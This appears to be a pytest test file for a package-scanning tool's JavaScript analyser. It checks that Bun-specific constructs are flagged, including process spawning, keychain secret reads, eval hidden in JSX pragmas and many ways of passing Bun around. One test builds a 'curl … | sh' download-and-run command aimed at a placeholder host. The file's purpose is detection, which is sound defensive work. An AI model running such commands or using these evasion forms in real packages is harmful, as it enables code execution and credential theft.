"""What Bun lets code do that Node does not: functions of its own, and comments that count."""

import pytest

from boomstack.features.js_ast import analyse_js
from boomstack.features.known_places import KEYCHAIN
from boomstack.features.schema import (
    KIND_CREDENTIALS,
    KIND_DYNAMIC_FUNCTION,
    KIND_DYNAMIC_NAME,
    KIND_ENV,
    KIND_EVAL,
    KIND_MODULE,
    KIND_REMOTE_COMMAND,
    KIND_SENSITIVE_PATH,
)

PROCESS = (KIND_MODULE, "child_process")


def seen(source, name="a.js", for_bun=True, **options):
    analysis = analyse_js(f"package/{name}", source, for_bun=for_bun, **options)
    return {(o.kind, o.detail) for o in analysis.observations} - {(KIND_MODULE, "bun")}


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        ("Bun.spawn(['a'])", {PROCESS}),
        ("globalThis.Bun['spawn' + 'Sync'](['a'])", {PROCESS}),
        ("await Bun.$`ls`", {PROCESS}),
        ("import { $ as sh } from 'bun'", {PROCESS}),
        ("import { 'spawn' as go } from 'bun'", {PROCESS}),
        ("import * as b from 'bun'", {PROCESS}),
        ("import b from 'bun'", {PROCESS}),
        ("const { spawn: go = 1 } = Bun", {PROCESS}),
        ("const { ['spawn']: go } = Bun", {PROCESS}),
        ("const { version, ...rest } = Bun", {PROCESS}),
        ("const { $ } = require('bun')", {PROCESS}),
        ("const { $ } = await import('bun')", {PROCESS}),
        ("require('bun').spawn(['a'])", {PROCESS}),
        ("use(require('bun'))", {PROCESS}),
        ("import { dlopen } from 'bun:ffi'", {PROCESS, (KIND_MODULE, "bun:ffi")}),
        ("Bun.connect({})", {(KIND_MODULE, "net")}),
        ("Bun.file('x')", {(KIND_MODULE, "fs")}),
        ("Bun.gunzipSync(x)", {(KIND_MODULE, "zlib")}),
        ("Bun.env.TOKEN", {(KIND_ENV, "")}),
        ("import.meta.env.TOKEN", {(KIND_ENV, "")}),
        (
            "Bun.secrets.get({})",
            {(KIND_SENSITIVE_PATH, "Bun.secrets"), (KIND_CREDENTIALS, KEYCHAIN)},
        ),
        ("Bun.plugin({})", {(KIND_DYNAMIC_FUNCTION, "Bun.plugin")}),
        ("new ShadowRealm().evaluate(x)", {(KIND_DYNAMIC_FUNCTION, "ShadowRealm")}),
        # Nothing worth a note.
        ("typeof Bun !== 'undefined' && Bun.version", set()),
        ("const { Glob, version } = require('bun')", set()),
        ("const { Glob } = await import('bun')", set()),
        ("import { type Server, Glob } from 'bun'", set()),
        ("other.spawn(['a']); my.env.TOKEN", set()),
    ],
)
def test_functions_of_bun(source, expected):
    assert seen(source, "a.mjs") == expected


@pytest.mark.parametrize(
    ("source", "name"),
    [
        ("export { spawn } from 'bun'", "a.mjs"),
        ("export * from 'bun'", "a.mjs"),
        ("export * as b from 'bun'", "a.mjs"),
        ("import b = require('bun')", "a.ts"),
        ("import b = globalThis.Bun", "a.ts"),
        ("import('bun').then((b) => b.spawn(['a']))", "a.js"),
        ("const b = Bun", "a.js"),
        ("let b; b = Bun", "a.js"),
        ("(b => b.spawn(['a']))(Bun)", "a.js"),
        ("const { Bun: b } = globalThis", "a.js"),
        ("const { Bun: { spawn } } = globalThis", "a.js"),
        ("const o = { b: Bun }", "a.js"),
        ("const o = { Bun }", "a.js"),
        ("const b = globalThis.Bun || {}", "a.js"),
        ("const b = ok && Bun", "a.js"),
        ("const b = ok ? Bun : 0", "a.js"),
        ("(Bun || x).spawn(['a'])", "a.js"),
        ("const f = () => Bun", "a.js"),
        ("const [b] = [Bun]", "a.js"),
        ("const b = { ...Bun }", "a.js"),
        ("export default Bun", "a.mjs"),
        ("export { Bun as b }", "a.mjs"),
        ("Reflect.get(Bun, name)", "a.js"),
        ("let spawn; ({ spawn } = Bun)", "a.js"),
        ("for (const { spawn } of [Bun]) spawn(['a'])", "a.js"),
        ("const b = (0, Bun)", "a.js"),
        ("const b = Bun as any", "a.ts"),
        ("const b = " + "(" * 20 + "Bun" + ")" * 20, "a.js"),
    ],
)
def test_all_of_bun_can_be_handed_on(source, name):
    assert PROCESS in seen(source, name)


@pytest.mark.parametrize(
    "source",
    [
        "if (Bun) a(); Bun ? a() : b(); while (!Bun) a();",
        "Bun && a(); const runtime = typeof Bun; `${typeof Bun}`",
        "const isBun = Bun !== undefined; const v = Bun.version;",
        "const name = Bun ? 'bun' : 'node';",
        "const { version } = Bun; const x = globalThis.Bun?.version;",
        "f(1, (Bun, 2)); const o = { Bun: 1 }; o.other;",
        "function f(Bun) {} class A { Bun() {} }",
    ],
)
def test_asking_for_bun_is_not_handing_it_on(source):
    assert seen(source) == set()


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        ("export { spawn } from 'bun'", True),
        ("export * from 'bun'", True),
        ("import b, { version } from 'bun'", False),
        ("const { Glob } = require('bun')", False),
        ("const { $ } = require('bun')", True),
        ("module.exports = require('bun')", True),
        ("Bun?.spawn(['a'])", True),
        ("Bun!.spawn(['a'])", True),
        ("Bun<> .spawn(['a'])", True),
        ("(globalThis.Bun).spawn(['a'])", True),
        ("Bunny.spawn(['a']); Bun.version", False),
    ],
)
def test_a_text_without_a_tree_shows_what_is_taken_from_bun(source, expected):
    assert (PROCESS in seen(source, use_tree=False)) == expected


@pytest.mark.parametrize(
    ("source", "module"),
    [
        ("Bun.redis.get(a)", "net"),
        ("import { sql } from 'bun'", "net"),
        ("new Bun.SQL(a)", "net"),
        ("Bun.dns.lookup(a)", "dns"),
        ("new Bun.WebView()", "http"),
    ],
)
def test_other_connections_of_bun(source, module):
    assert (KIND_MODULE, module) in seen(source)


@pytest.mark.parametrize("use_tree", [True, False])
@pytest.mark.parametrize(
    ("source", "as_code"),
    [
        ("import './x.json' with { type: 'ts' }", True),
        ("import a from './x.json' with { 'type': \"jsx\" }", True),
        ("import './x.json' assert { type: 'js' }", True),
        ("export * from './x.json' with { type: 'tsx' }", True),
        ("import('./x.json', { with: { type: 'ts' } })", True),
        ("import('./x.json', options)", True),
        # Only the type itself counts.
        ("import './x.json' with { /* type: 'json' */ type: 'ts' }", True),
        ("import './x.json' with { type: 'j\\x73on' }", True),
        ("import('./x.json', { with: { type: 'json' }, ...options })", True),
        ("import './x.json' with { type: 'json' }", False),
        ("import a from './x.json' with { type: 'text', }", False),
        ("import('./x.json', { with: { type: \"file\" } })", False),
        ("import './x.json'", False),
        ("require('./x.json')", False),
    ],
)
def test_an_import_can_say_that_a_file_is_code(source, as_code, use_tree):
    analysis = analyse_js("package/a.mjs", source, for_bun=True, use_tree=use_tree)
    assert analysis.run_as_code == ({"./x.json"} if as_code else set())
    assert "./x.json" in analysis.relative_requires
    analysis = analyse_js("package/a.mjs", source, use_tree=use_tree)
    assert analysis.run_as_code == set()


@pytest.mark.parametrize("source", ["Bun.spawn(['a'])", "Bun.secrets", "Bun.plugin({})"])
def test_they_only_count_in_a_scan_for_bun(source):
    assert seen(source) != set()
    assert seen(source, for_bun=False) == set()
    assert seen(source, use_tree=False) != set()
    assert seen(source, use_tree=False, for_bun=False) == set()


@pytest.mark.parametrize("use_tree", [True, False])
def test_the_passwords_of_the_system_are_logins(use_tree):
    found = seen("await Bun.secrets.get({})", use_tree=use_tree)
    assert found == {(KIND_SENSITIVE_PATH, "Bun.secrets"), (KIND_CREDENTIALS, KEYCHAIN)}


@pytest.mark.parametrize("call", ["Bun.$", "$"])
def test_the_shell_of_bun_can_download_and_run(call):
    command = " ".join(["curl", "https://example.test/a", "|", "sh"])
    assert (KIND_REMOTE_COMMAND, "$") in seen(f"{call}`{command}`")


@pytest.mark.parametrize(
    ("pragma", "expected"),
    [
        ("/** @jsx eval */", (KIND_EVAL, "")),
        ("// @jsx globalThis['eval']", (KIND_EVAL, "")),
        ("/* @jsx ev\\u0061l*/", (KIND_EVAL, "")),
        ("/** @jsxFrag (0,eval) */", (KIND_EVAL, "")),
        ("/** @jsx require */", (KIND_DYNAMIC_NAME, "require")),
        ("/** @jsx (Bun.spawn(['a']),h) */", PROCESS),
    ],
)
def test_a_comment_can_choose_what_jsx_calls(pragma, expected):
    assert expected in seen(f"{pragma}\nconst a = <b/>;", "a.jsx")
    assert expected not in seen(f"{pragma}\nconst a = 1;", "a.jsx")
    assert expected not in seen(f"{pragma}\nconst a = <b/>;", "a.jsx", for_bun=False)


@pytest.mark.parametrize(
    "pragma", ["/** @jsx h */", "// @jsx React.createElement", "/* the @jsx pragma. */"]
)
def test_ordinary_functions_for_jsx_are_not_reported(pragma):
    for use_tree in (True, False):
        assert seen(f"{pragma}\nconst a = <b/>;", "a.jsx", use_tree=use_tree) == set()


@pytest.mark.parametrize("function", ["eval", "require", "(x,y)", "ev\\u0061l"])
def test_a_comment_that_chooses_more_than_a_name_is_seen_in_text(function):
    source = f"/* @jsx {function} */ const a = <b/>;"
    assert (KIND_DYNAMIC_FUNCTION, "JSX") in seen(source, "a.jsx", use_tree=False)


@pytest.mark.parametrize("use_tree", [True, False])
def test_a_comment_can_name_the_module_for_jsx(use_tree):
    source = "// @jsxImportSource ./lib\nconst a = <b/>;"
    analysis = analyse_js("package/a.jsx", source, for_bun=True, use_tree=use_tree)
    assert "./lib/jsx-dev-runtime" in analysis.relative_requires
    assert "./lib/jsx-runtime" in analysis.relative_requires


def test_jsx_loads_react_by_itself():
    analysis = analyse_js("package/a.tsx", "const a = <b/>;", for_bun=True)
    assert "react/jsx-dev-runtime" in analysis.package_requires
    assert analysis.observations == []


@pytest.mark.parametrize("name", ["data.txt", "command"])
def test_files_with_other_names_can_be_typescript(name):
    typed = "const a: number = 1; require('net');"
    for source in (typed, "const a = <any>1; require('net');", "require('net')"):
        analysis = analyse_js(f"package/{name}", source, for_bun=True)
        assert not analysis.uncertain
        assert [o.detail for o in analysis.observations] == ["net"]
    assert analyse_js(f"package/{name}", "const = = 1", for_bun=True).uncertain


def test_many_comments_for_jsx_take_linear_time_as_text():
    source = "/*@jsx a*/<a/>@jsxImportSource x " * 8_000
    assert seen(source, "a.jsx", use_tree=False) == set()
